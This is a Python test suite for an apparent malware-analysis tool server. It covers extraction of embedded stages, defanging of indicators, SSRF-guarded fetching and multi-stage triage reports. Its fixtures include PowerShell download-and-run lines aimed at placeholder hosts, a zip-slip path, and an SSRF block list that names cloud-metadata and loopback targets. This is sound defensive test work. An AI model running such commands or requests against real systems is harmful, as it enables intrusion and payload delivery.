"""Offline tests for static stage extraction, guarded retrieval, and recursive triage."""

import asyncio
import hashlib
import io
import json
import os
from pathlib import Path
import socket
import struct
import tempfile
import unittest
from unittest.mock import AsyncMock, patch
import zipfile

# Ensure the package parent and package root are importable.
pkg_root = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
parent_dir = os.path.dirname(pkg_root)
if parent_dir not in __import__("sys").path:
    __import__("sys").path.insert(0, parent_dir)
if pkg_root not in __import__("sys").path:
    __import__("sys").path.insert(1, pkg_root)

from mal_mcp import server
from mal_mcp.reporting import result_status
from mal_mcp.tools import stages


def _minimal_pe(overlay: bytes = b"", text: bytes = b"") -> bytes:
    """Build a small pefile-parseable PE32 fixture without external tooling."""
    image = bytearray(0x400)
    image[0:2] = b"MZ"
    struct.pack_into("<I", image, 0x3C, 0x40)
    image[0x40:0x44] = b"PE\x00\x00"
    coff = 0x44
    struct.pack_into("<HHIIIHH", image, coff, 0x14C, 1, 0, 0, 0, 0xE0, 0x0102)
    opt = coff + 20
    struct.pack_into("<H", image, opt, 0x10B)
    struct.pack_into("<I", image, opt + 32, 0x1000)
    struct.pack_into("<I", image, opt + 36, 0x200)
    struct.pack_into("<I", image, opt + 56, 0x2000)
    struct.pack_into("<I", image, opt + 60, 0x200)
    struct.pack_into("<H", image, opt + 68, 3)
    struct.pack_into("<I", image, opt + 92, 16)
    section = opt + 0xE0
    image[section:section + 8] = b".text\x00\x00\x00"
    struct.pack_into("<I", image, section + 8, 0x200)
    struct.pack_into("<I", image, section + 12, 0x1000)
    struct.pack_into("<I", image, section + 16, 0x200)
    struct.pack_into("<I", image, section + 20, 0x200)
    struct.pack_into("<I", image, section + 36, 0x60000020)
    body = b"\x90\x90\x90\xc3" + text
    image[0x200:0x200 + min(len(body), 0x200)] = body[:0x200]
    return bytes(image) + overlay


def _zip_bytes(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in members.items():
            archive.writestr(name, data)
    return buffer.getvalue()


class _FakeResponse:
    def __init__(self, status=200, headers=None, chunks=None):
        self.status = status
        self._headers = headers or {}
        self._chunks = list(chunks or [])
        self.read_calls = []

    def getheaders(self):
        return list(self._headers.items())

    def read(self, amount=-1):
        self.read_calls.append(amount)
        if amount is None or amount < 0:
            data = b"".join(self._chunks)
            self._chunks = []
            return data
        if not self._chunks:
            return b""
        chunk = self._chunks[0]
        if len(chunk) <= amount:
            self._chunks.pop(0)
            return chunk
        self._chunks[0] = chunk[amount:]
        return chunk[:amount]


class _FakeConnection:
    responses = {}
    requests = []

    def __init__(self, host, port, resolved, timeout, context):
        self.host = host
        self.port = port
        self.resolved = resolved
        self.timeout = timeout
        self.context = context
        self.closed = False

    def request(self, method, target, headers=None):
        _FakeConnection.requests.append((self.host, method, target))
        response = _FakeConnection.responses.get((self.host, target))
        if response is None:
            response = _FakeConnection.responses.get(self.host)
        if response is None:
            raise AssertionError(f"Unexpected request to {self.host}{target}")
        if callable(response):
            response = response(self)
        self._response = response

    def getresponse(self):
        return self._response

    def close(self):
        self.closed = True


class TestStageTools(unittest.IsolatedAsyncioTestCase):

    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name).resolve()
        self.samples = self.root / "samples"
        self.output = self.root / "output"
        self.samples.mkdir()
        self.output.mkdir()
        env = patch.dict(os.environ, {
            "MAL_MCP_SAMPLE_ROOT": str(self.samples),
            "MAL_MCP_OUTPUT_ROOT": str(self.output),
            "MAL_MCP_ENABLE_DYNAMIC": "0",
            "MAL_MCP_ENABLE_SHELL": "0",
        })
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("MAL_MCP_ENABLE_STAGE_FETCH", None)
        self.addCleanup(self._restore_fetch_env)

    def _restore_fetch_env(self):
        os.environ.pop("MAL_MCP_ENABLE_STAGE_FETCH", None)

    def _write_sample(self, name: str, data: bytes) -> Path:
        path = self.samples / name
        path.write_bytes(data)
        return path

    def _extract(self, path: Path, workspace: Path | None = None) -> dict:
        return stages.extract_stage_candidates_structured(
            str(path),
            workspace_dir=str(workspace or (self.output / "extracted")),
        )

    def test_new_tools_registered(self):
        names = set(server.mcp._tool_manager._tools.keys())
        self.assertTrue({"extract_stage_candidates", "fetch_stage_static", "multistage_static_triage"}.issubset(names))
        self.assertEqual(len(names), 54)

    def test_extract_pe_overlay_embedded_pe_and_iocs(self):
        child = _minimal_pe(text=b"child-stage")
        root_bytes = _minimal_pe(
            overlay=child,
            text=(
                b"https://evil.example.com/stage2.bin "
                b"powershell -enc AAAA "
                b"URLDownloadToFileA "
                b"http://93.184.216.34/drop.exe"
            ),
        )
        root = self._write_sample("dropper.exe", root_bytes)
        result = self._extract(root, self.output / "ext_pe")
        self.assertEqual(result["source"]["type"], "pe32")
        self.assertEqual(len(result["artifacts"]), 1)
        artifact = result["artifacts"][0]
        self.assertEqual(artifact["type"], "pe32")
        self.assertEqual(artifact["sha256"], hashlib.sha256(child).hexdigest())
        self.assertTrue(Path(artifact["path"]).is_file())
        self.assertEqual(Path(artifact["path"]).read_bytes(), child)
        self.assertIn(str(self.output), artifact["path"])
        self.assertTrue(any(p["kind"] == "embedded_pe" and p["offset"] == 0x400 for p in artifact["provenance"]))
        self.assertIn("hxxps://evil[.]example[.]com/stage2.bin", result["iocs"]["urls"])
        self.assertIn("93.184.216[.]34", result["iocs"]["ipv4"])
        self.assertIn("https://evil.example.com/stage2.bin", result["raw_urls"])
        self.assertTrue(any("powershell" in command.lower() for command in result["iocs"]["commands"]))

        public = asyncio.run(stages.extract_stage_candidates(str(root), output_dir=str(self.output / "public_ext")))
        self.assertIn("Static Stage Candidate Extraction", public)
        self.assertIn("embedded_pe", public)
        self.assertIn("evil[.]example[.]com", public)
        self.assertNotIn("https://evil.example.com", public)
        self.assertEqual(result_status(public), "ok")

    def test_extract_overlay_zip_and_zip_members_safely(self):
        inner = _zip_bytes({"stage2.ps1": b"Invoke-WebRequest https://stage.example.net/x.ps1"})
        root = self._write_sample("archive_dropper.exe", _minimal_pe(overlay=inner))
        result = self._extract(root, self.output / "ext_zip_overlay")
        self.assertEqual(len(result["artifacts"]), 1)
        zip_artifact = result["artifacts"][0]
        self.assertEqual(zip_artifact["type"], "zip")
        self.assertEqual(zip_artifact["provenance"][0]["kind"], "embedded_zip")
        self.assertEqual(zip_artifact["provenance"][0]["offset"], 0x400)

        archive = self._write_sample("bundle.zip", _zip_bytes({
            "../../evil/stage.ps1": b"powershell -w hidden -c IWR https://next.example.org/p.ps1",
            "payload.exe": _minimal_pe(),
            "duplicate_payload.exe": _minimal_pe(),
            "empty.txt": b"",
        }))
        extracted = self._extract(archive, self.output / "ext_zip")
        self.assertEqual(extracted["source"]["type"], "zip")
        types = sorted(artifact["type"] for artifact in extracted["artifacts"])
        self.assertIn("script:ps1", types)
        self.assertIn("pe32", types)
        self.assertEqual(len(extracted["artifacts"]), 2)  # duplicate PE deduped
        for artifact in extracted["artifacts"]:
            path = Path(artifact["path"]).resolve()
            self.assertTrue(path.is_relative_to((self.output / "ext_zip").resolve()))
            self.assertNotIn("..", str(path))
            self.assertTrue(any(p["kind"] == "zip_member" for p in artifact["provenance"]))

    def test_extract_zip_member_limit_sets_partial_notes(self):
        archive = self._write_sample("many.zip", _zip_bytes({
            "one.ps1": b"Write-Host one",
            "two.ps1": b"Write-Host two",
            "three.ps1": b"Write-Host three",
        }))
        with patch.object(stages, "MAX_ZIP_MEMBERS", 1):
            result = self._extract(archive, self.output / "ext_zip_limit")
            public = asyncio.run(stages.extract_stage_candidates(str(archive), output_dir=str(self.output / "ext_zip_limit_public")))
        self.assertEqual(len(result["artifacts"]), 1)
        self.assertTrue(result["limit_reached"])
        self.assertTrue(any("ZIP member limit" in note for note in result["notes"]))
        self.assertEqual(result_status(public), "partial")

    def test_extract_candidates_confinement(self):
        outside = self.root / "outside.exe"
        outside.write_bytes(_minimal_pe())
        result = asyncio.run(stages.extract_stage_candidates(str(outside)))
        self.assertIn("[-] Security Refusal", result)

    def test_fetch_disabled_by_default_and_server_gate(self):
        res_direct = asyncio.run(stages.fetch_stage_static("https://example.com/a.bin"))
        self.assertIn("disabled by default for security", res_direct)
        self.assertEqual(result_status(res_direct), "skipped")
        res_server = asyncio.run(server.fetch_stage_static("https://example.com/a.bin"))
        self.assertIn("disabled by default for security", res_server)
        self.assertEqual(result_status(res_server), "skipped")

    def test_validate_fetch_url_blocks_ssrf_and_non_https(self):
        public_resolver = lambda host, port: [
            (socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("93.184.216.34", port))
        ]
        valid = stages._validate_fetch_url("https://example.com/path?x=1", resolver=public_resolver)
        self.assertEqual(valid["host"], "example.com")
        self.assertEqual(valid["resolved"]["ip"], "93.184.216.34")
        self.assertEqual(valid["target"], "/path?x=1")

        private_resolver = lambda host, port: [
            (socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("10.0.0.5", port))
        ]
        mixed_resolver = lambda host, port: [
            (socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("93.184.216.34", port)),
            (socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("127.0.0.1", port)),
        ]
        for url in (
            "http://example.com/payload",
            "ftp://example.com/payload",
            "https://user:pass@example.com/payload",
            "https://127.0.0.1/payload",
            "https://10.0.0.1/payload",
            "https://169.254.169.254/latest/meta-data",
            "https://[::1]/payload",
            "https://example.com/\r\nX-Test: 1",
            "https://example.com/" + "a" * 3000,
        ):
            with self.assertRaises(stages._FetchRefusal, msg=url):
                stages._validate_fetch_url(url, resolver=public_resolver)
        with self.assertRaises(stages._FetchRefusal):
            stages._validate_fetch_url("https://example.com/a", resolver=private_resolver)
        with self.assertRaises(stages._FetchRefusal):
            stages._validate_fetch_url("https://example.com/a", resolver=mixed_resolver)

    def test_download_stage_bytes_redirects_and_limits(self):
        def resolver(host, port):
            return [(socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("93.184.216.34", port))]

        old_responses = _FakeConnection.responses
        old_requests = _FakeConnection.requests
        _FakeConnection.responses = {}
        _FakeConnection.requests = []
        self.addCleanup(lambda: (setattr(_FakeConnection, "responses", old_responses), setattr(_FakeConnection, "requests", old_requests)))
        try:
            with patch.object(stages, "_resolve_host", side_effect=resolver), \
                 patch.object(stages, "_PinnedHTTPSConnection", _FakeConnection):
                _FakeConnection.responses[("a.test", "/start")] = _FakeResponse(
                    200, {"content-type": "application/octet-stream"}, [b"hello ", b"world"]
                )
                content = stages._download_stage_bytes("https://a.test/start", max_bytes=100, timeout=5)
                self.assertEqual(content["content"], b"hello world")
                self.assertEqual(content["http_status"], 200)
                self.assertEqual(content["content_type"], "application/octet-stream")
                self.assertEqual(content["redirects"], 0)

                _FakeConnection.responses.clear()
                _FakeConnection.responses[("a.test", "/redir")] = _FakeResponse(302, {"Location": "/final"})
                _FakeConnection.responses[("a.test", "/final")] = _FakeResponse(200, {}, [b"final"])
                redirected = stages._download_stage_bytes("https://a.test/redir", max_bytes=100, timeout=5)
                self.assertEqual(redirected["content"], b"final")
                self.assertEqual(redirected["redirects"], 1)
                self.assertEqual(redirected["final_url"], "https://a.test/final")

                _FakeConnection.responses.clear()
                _FakeConnection.responses[("a.test", "/badredir")] = _FakeResponse(302, {"Location": "http://127.0.0.1/private"})
                with self.assertRaises(stages._FetchRefusal):
                    stages._download_stage_bytes("https://a.test/badredir", max_bytes=100, timeout=5)

                _FakeConnection.responses.clear()
                _FakeConnection.responses[("a.test", "/loop")] = _FakeResponse(302, {"Location": "/loop"})
                with self.assertRaises(stages._FetchError) as ctx:
                    stages._download_stage_bytes("https://a.test/loop", max_bytes=100, timeout=5, max_redirects=2)
                self.assertIn("Redirect limit", str(ctx.exception))

                _FakeConnection.responses.clear()
                _FakeConnection.responses[("a.test", "/big")] = _FakeResponse(200, {}, [b"x" * 20, b"y" * 20])
                with self.assertRaises(stages._FetchError) as ctx:
                    stages._download_stage_bytes("https://a.test/big", max_bytes=10, timeout=5)
                self.assertIn("exceeded", str(ctx.exception))

                _FakeConnection.responses.clear()
                _FakeConnection.responses[("a.test", "/declared")] = _FakeResponse(200, {"Content-Length": "100"}, [b"x"])
                with self.assertRaises(stages._FetchError) as ctx:
                    stages._download_stage_bytes("https://a.test/declared", max_bytes=10, timeout=5)
                self.assertIn("Content-Length", str(ctx.exception))
        finally:
            pass

    def test_fetch_stage_static_saves_and_hashes_without_execution(self):
        os.environ["MAL_MCP_ENABLE_STAGE_FETCH"] = "1"
        payload = _minimal_pe(text=b"fetched")

        def fake_download(url, *, max_bytes, timeout, max_redirects=3):
            self.assertEqual(url, "https://example.com/payload.exe")
            return {
                "content": payload,
                "http_status": 200,
                "final_url": "https://example.com/payload.exe",
                "redirects": 0,
                "hops": ["hxxps://example[.]com/payload.exe"],
                "content_type": "application/octet-stream",
                "content_length": str(len(payload)),
            }

        with patch.object(stages, "_download_stage_bytes", side_effect=fake_download):
            result = stages.fetch_stage_static_structured(
                "https://example.com/payload.exe",
                workspace_dir=str(self.output / "fetched"),
            )
        self.assertTrue(result["ok"])
        saved = Path(result["path"])
        self.assertTrue(saved.is_file())
        self.assertEqual(saved.read_bytes(), payload)
        self.assertEqual(result["sha256"], hashlib.sha256(payload).hexdigest())
        self.assertEqual(result["type"], "pe32")
        self.assertTrue(saved.resolve().is_relative_to((self.output / "fetched").resolve()))

        with patch.object(stages, "_download_stage_bytes", side_effect=fake_download):
            report = asyncio.run(stages.fetch_stage_static("https://example.com/payload.exe", output_dir=str(self.output / "fetch_public")))
        self.assertIn("Stage Retrieved for Static Analysis", report)
        self.assertIn("NOT executed", report)
        self.assertIn("SHA256:", report)
        self.assertEqual(result_status(report), "ok")

    async def test_multistage_depth_edges_signature_behavior_and_iocs(self):
        child = _minimal_pe(text=b"child")
        root = self._write_sample(
            "root.exe",
            _minimal_pe(
                overlay=child,
                text=b"powershell -enc AAAA URLDownloadToFileA https://stage.example.com/next.exe",
            ),
        )
        async def die(path, *args, **kwargs):
            return "=== DetectItEasy Analysis ===\nPE32"

        async def yara(path, *args, **kwargs):
            return "=== YARA Scan Results ===\nTotal Matches: 0"

        async def sig(path, *args, **kwargs):
            return "=== Authenticode Signature ===\nVerified:\tUnsigned\nPublisher:\tN/A"

        async def pe(path, *args, **kwargs):
            return "=== PE Structure & Capability Profile ===\nImports: URLDownloadToFileA, CreateProcess"

        async def capa(path, *args, **kwargs):
            return (
                "=== CAPA Capability Analysis ===\n"
                "? ATT&CK Tactic ? ATT&CK Technique ?\n"
                "? EXECUTION ? Command and Scripting Interpreter [T1059] ?\n"
                "? COMMAND AND CONTROL ? Ingress Tool Transfer [T1105] ?\n"
            )

        async def simple(path, *args, **kwargs):
            return "=== Static check ===\nok"

        with patch.multiple(
            stages,
            die_analyze=die,
            yara_scan=simple,
            sigcheck_analyze=sig,
            pe_info=pe,
            entropy_analysis=simple,
            capa_analyze=capa,
            floss_extract_strings=simple,
        ):
            output = await stages.multistage_static_triage(str(root), max_depth=1, allow_fetch=False)

        self.assertIn("Stages analyzed: 2", output)
        self.assertEqual(result_status(output), "partial")  # unfetched candidate URL gap
        json_line = next(line for line in output.splitlines() if line.startswith("Saved: ") and line.endswith("report.json"))
        report_path = Path(json_line.split("Saved: ", 1)[1])
        data = json.loads(report_path.read_text(encoding="utf8"))
        self.assertEqual(data["status"], "partial")
        self.assertEqual(len(data["stages"]), 2)
        root_stage = next(stage for stage in data["stages"] if stage["name"] == "root.exe")
        child_stage = next(stage for stage in data["stages"] if stage["name"] != "root.exe")
        self.assertEqual(root_stage["stage_id"], "S001")
        self.assertEqual(child_stage["stage_id"], "S002")
        self.assertIn("S002", root_stage["child_ids"])
        self.assertIn("S001", child_stage["parent_ids"])
        self.assertEqual(child_stage["sha256"], hashlib.sha256(child).hexdigest())
        self.assertEqual(child_stage["provenance"][0]["kind"], "embedded_pe")
        self.assertEqual(child_stage["provenance"][0]["parent_stage"], "S001")
        self.assertTrue(any(edge["from"] == "S001" and edge["to"] == "S002" for edge in data["edges"]))
        self.assertEqual(root_stage["signature"]["status"], "unsigned")
        self.assertEqual(root_stage["behavior"]["likely_role"], "downloader/dropper indicators present")
        self.assertTrue(root_stage["behavior"]["capa_ttps"])
        self.assertIn("hxxps://stage[.]example[.]com/next.exe", data["aggregated_iocs"]["urls"])
        self.assertTrue(any("allow_fetch=False" in gap for gap in data["gaps"]))
        self.assertTrue(Path(root_stage["evidence_path"]).is_file())
        md_path = report_path.with_name("report.md")
        self.assertTrue(md_path.is_file())
        self.assertIn("Multi-Stage Static Analysis Report", md_path.read_text(encoding="utf8"))

        # max_depth=0 still analyzes root but records unexpanded candidates as a gap.
        with patch.multiple(
            stages,
            die_analyze=die,
            yara_scan=simple,
            sigcheck_analyze=sig,
            pe_info=pe,
            entropy_analysis=simple,
            capa_analyze=capa,
            floss_extract_strings=simple,
        ):
            shallow = await stages.multistage_static_triage(str(root), max_depth=0, allow_fetch=False)
        self.assertIn("Stages analyzed: 1", shallow)
        shallow_json = next(line for line in shallow.splitlines() if line.startswith("Saved: ") and line.endswith("report.json"))
        shallow_data = json.loads(Path(shallow_json.split("Saved: ", 1)[1]).read_text(encoding="utf8"))
        self.assertEqual(len(shallow_data["stages"]), 1)
        self.assertTrue(any("max_depth=0" in gap for gap in shallow_data["gaps"]))

    async def _run_static_fixture(self, sample: Path) -> dict:
        with patch.object(stages, "_run_stage_tool", return_value={"status": "ok", "output": "fixture"}):
            preview = await stages.multistage_static_triage(str(sample))
        json_path = next(
            Path(line.removeprefix("Saved: ")) for line in preview.splitlines()
            if line.startswith("Saved: ") and line.endswith("report.json")
        )
        report = json.loads(json_path.read_text(encoding="utf-8"))
        markdown = json_path.with_suffix(".md").read_text(encoding="utf-8")
        self.assertEqual(result_status(preview), report["status"])
        self.assertIn(f"**Report status**: `{report['status']}`", markdown)
        for gap in report["gaps"]:
            self.assertIn(gap, markdown)
        return report

    async def test_stage_limit_reports_pending_candidates(self):
        sample = self._write_sample("letters.zip", _zip_bytes({
            "a.txt": b"First document", "b.txt": b"Second document", "c.txt": b"Third document",
        }))
        with patch.object(stages, "MAX_STAGE_ANALYSIS_STAGES", 2):
            report = await self._run_static_fixture(sample)
        self.assertEqual(len(report["stages"]), 2)
        self.assertEqual(report["status"], "partial")
        self.assertEqual(len(report["gaps"]), 1)
        self.assertIn("Stage analysis limit reached (2)", report["gaps"][0])
        self.assertIn("2 unique candidates", report["gaps"][0])

    async def test_stage_limit_links_duplicate_without_false_gap(self):
        sample = self._write_sample("folders.zip", _zip_bytes({
            "first.zip": _zip_bytes({"a.txt": b"Shared document"}),
            "second.zip": _zip_bytes({"b.txt": b"Shared document"}),
        }))
        with patch.object(stages, "MAX_STAGE_ANALYSIS_STAGES", 4):
            report = await self._run_static_fixture(sample)
        self.assertEqual(report["status"], "ok")
        self.assertEqual(report["gaps"], [])
        self.assertEqual(len(report["stages"]), 4)
        self.assertCountEqual(report["stages"][-1]["parent_ids"], ["S002", "S003"])

    async def test_missing_multistage_report_marks_preview_and_survivor_partial(self):
        sample = self._write_sample("document.txt", b"Test document")
        original_open = Path.open
        for denied, survivor in (("report.md", "report.json"), ("report.json", "report.md")):
            def deny_one(path, *args, **kwargs):
                if path.name == denied:
                    raise PermissionError("fixture")
                return original_open(path, *args, **kwargs)

            with self.subTest(denied=denied), patch.object(Path, "open", deny_one), \
                 patch.object(stages, "_run_stage_tool", return_value={"status": "ok", "output": "fixture"}):
                preview = await stages.multistage_static_triage(str(sample))
                self.assertEqual(result_status(preview), "partial")
                self.assertIn("**Report status**: `partial`", preview)
                self.assertIn(f"Could not save {denied}", preview)
                saved, = [Path(line.removeprefix("Saved: ")) for line in preview.splitlines()
                          if line.startswith("Saved: ")]
                self.assertEqual(saved.name, survivor)
                body = saved.read_text(encoding="utf8")
                if survivor.endswith(".json"):
                    self.assertEqual(json.loads(body)["status"], "partial")
                else:
                    self.assertIn("**Report status**: `partial`", body)
                self.assertIn(f"Could not save {denied}", body)

    async def test_stage_evidence_write_error_is_partial(self):
        sample = self._write_sample("document.txt", b"Test document")
        original_open = Path.open

        def deny_evidence(path, *args, **kwargs):
            if path.name == "evidence.txt":
                raise PermissionError("fixture")
            return original_open(path, *args, **kwargs)

        with patch.object(Path, "open", deny_evidence):
            report = await self._run_static_fixture(sample)
        stage = report["stages"][0]
        self.assertEqual(report["status"], "partial")
        self.assertEqual(stage["status"], "partial")
        self.assertEqual(stage["evidence_path"], "")
        self.assertIn("Could not save stage evidence: PermissionError", stage["notes"])
        self.assertTrue(any("S001" in gap and "PermissionError" in gap for gap in report["gaps"]))

    async def test_multistage_fetch_disabled_does_not_contact_network(self):
        root = self._write_sample("script.ps1", b"powershell -c IWR https://stage.example.com/next.ps1")
        async def simple(path, *args, **kwargs):
            return "ok"

        with patch.multiple(stages, die_analyze=simple, yara_scan=simple), \
             patch.object(stages, "_download_stage_bytes", side_effect=AssertionError("network should not be called")):
            output = await stages.multistage_static_triage(str(root), max_depth=2, allow_fetch=True)
        self.assertIn("Stages analyzed: 1", output)
        data = json.loads(next(
            Path(line.split("Saved: ", 1)[1]).read_text(encoding="utf8")
            for line in output.splitlines() if line.startswith("Saved: ") and line.endswith("report.json")
        ))
        self.assertTrue(any("MAL_MCP_ENABLE_STAGE_FETCH" in gap for gap in data["gaps"]))
        self.assertTrue(any("allow_fetch" not in gap and "disabled" in gap for gap in data["gaps"]))
        self.assertEqual(data["fetch_attempts"], [])
        self.assertEqual(data["status"], "partial")

    async def test_multistage_deduplicates_repeated_url_fetches(self):
        os.environ["MAL_MCP_ENABLE_STAGE_FETCH"] = "1"
        root = self._write_sample(
            "duplicate_url.ps1",
            b"powershell -c IWR https://stage.example.com/next.ps1\n"
            b"powershell -c IWR https://stage.example.com/next.ps1\n",
        )
        calls = []

        def fake_download(url, *, max_bytes, timeout, max_redirects=3):
            calls.append(url)
            return {
                "content": b"Write-Host done\n",
                "http_status": 200,
                "final_url": "https://stage.example.com/next.ps1",
                "redirects": 0,
                "hops": ["hxxps://stage[.]example[.]com/next.ps1"],
                "content_type": "text/plain",
                "content_length": "18",
            }

        async def simple(path, *args, **kwargs):
            return "ok"

        with patch.multiple(stages, die_analyze=simple, yara_scan=simple), \
             patch.object(stages, "_download_stage_bytes", side_effect=fake_download):
            output = await stages.multistage_static_triage(str(root), max_depth=1, allow_fetch=True)
        self.assertIn("Stages analyzed: 2", output)
        self.assertEqual(calls, ["https://stage.example.com/next.ps1"])
        data = json.loads(next(
            Path(line.split("Saved: ", 1)[1]).read_text(encoding="utf8")
            for line in output.splitlines() if line.startswith("Saved: ") and line.endswith("report.json")
        ))
        self.assertEqual(len(data["fetch_attempts"]), 1)

    async def test_multistage_fetch_enabled_links_retrieved_stage(self):
        os.environ["MAL_MCP_ENABLE_STAGE_FETCH"] = "1"
        root = self._write_sample("script.ps1", b"powershell -c IWR https://stage.example.com/next.ps1")
        fetched_payload = b"powershell -c Start-BitsTransfer https://stage.example.com/final.exe\n"

        def fake_download(url, *, max_bytes, timeout, max_redirects=3):
            return {
                "content": fetched_payload,
                "http_status": 200,
                "final_url": "https://stage.example.com/next.ps1",
                "redirects": 0,
                "hops": ["hxxps://stage[.]example[.]com/next[.]ps1"],
                "content_type": "text/plain",
                "content_length": str(len(fetched_payload)),
            }

        async def simple(path, *args, **kwargs):
            return "ok"

        with patch.multiple(stages, die_analyze=simple, yara_scan=simple), \
             patch.object(stages, "_download_stage_bytes", side_effect=fake_download):
            output = await stages.multistage_static_triage(str(root), max_depth=1, allow_fetch=True)
        self.assertIn("Stages analyzed: 2", output)
        data = json.loads(next(
            Path(line.split("Saved: ", 1)[1]).read_text(encoding="utf8")
            for line in output.splitlines() if line.startswith("Saved: ") and line.endswith("report.json")
        ))
        self.assertEqual(len(data["fetch_attempts"]), 1)
        self.assertEqual(data["fetch_attempts"][0]["status"], "ok")
        self.assertEqual(data["fetch_attempts"][0]["stage_id"], "S002")
        self.assertTrue(any(edge["provenance"].get("kind") == "fetched_url" for edge in data["edges"]))
        self.assertEqual(data["stages"][1]["sha256"], hashlib.sha256(fetched_payload).hexdigest())
        self.assertIn("stage[.]example[.]com", json.dumps(data["aggregated_iocs"]))

    async def test_multistage_confinement(self):
        outside = self.root / "outside.exe"
        outside.write_bytes(_minimal_pe())
        result = await stages.multistage_static_triage(str(outside))
        self.assertIn("[-] Security Refusal", result)


if __name__ == "__main__":
    unittest.main()
